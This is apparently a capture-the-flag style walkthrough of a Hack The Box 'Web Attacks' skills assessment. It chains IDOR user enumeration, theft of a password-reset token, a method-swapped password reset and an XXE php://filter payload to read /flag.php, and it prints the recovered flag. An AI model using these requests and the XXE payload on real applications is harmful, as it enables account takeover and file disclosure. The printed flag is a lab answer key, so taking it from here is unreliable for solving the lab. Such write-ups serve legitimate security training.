---
icon: shield-halved
noIndex: true
---


# Skills assessment

## Web Attacks - Skills Assessment

### Scenario

You are performing a web application penetration test for a software development company, and they task you with testing the latest build of their social networking web application. Try to utilize the various techniques you learned in this module to identify and exploit multiple vulnerabilities found in the web application.

The login details are provided in the question below.

<details>

<summary>Try to escalate your privileges and exploit different vulnerabilities to read the flag at '/flag.php'</summary>

id administrator :

{% code overflow="wrap" %}
```http
GET /api.php/user/52 HTTP/1.1
```
{% endcode %}

{% code overflow="wrap" %}
```json
{
   "uid":"52",
   "username":"a.corrales",
   "full_name":"Amor Corrales",
   "company":"Administrator"
}
```
{% endcode %}

Get token administrator

{% code overflow="wrap" %}
```http
GET /api.php/token/52 HTTP/1.1
```
{% endcode %}

{% code overflow="wrap" %}
```json
{
   "token":"e51a85fa-17ac-11ec-8e51-e78234eb7b0c"
}
```
{% endcode %}

Change administrator password (change requests method)

{% code overflow="wrap" %}
```http
GET /reset.php?uid=52&token=e51a85fa-17ac-11ec-8e51-e78234eb7b0c&password=admin HTTP/1.1
```
{% endcode %}

a.corrales:admin

{% code overflow="wrap" %}
```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE name [

    
<!ENTITY flag SYSTEM "php://filter/convert.base64-encode/resource=/flag.php">

]>
<root>
	<name>&flag;</name>
	<details>2</details>
	<date>2026-04-27</date>
</root>
```
{% endcode %}

* Event 'PD9waHAgJGZsYWcgPSAiSFRCe200NTczcl93M2JfNDc3NGNrM3J9IjsgPz4K' has been created.

{% code overflow="wrap" %}
```bash
HTB{m4573r_w3b_4774ck3r}
```
{% endcode %}

</details>
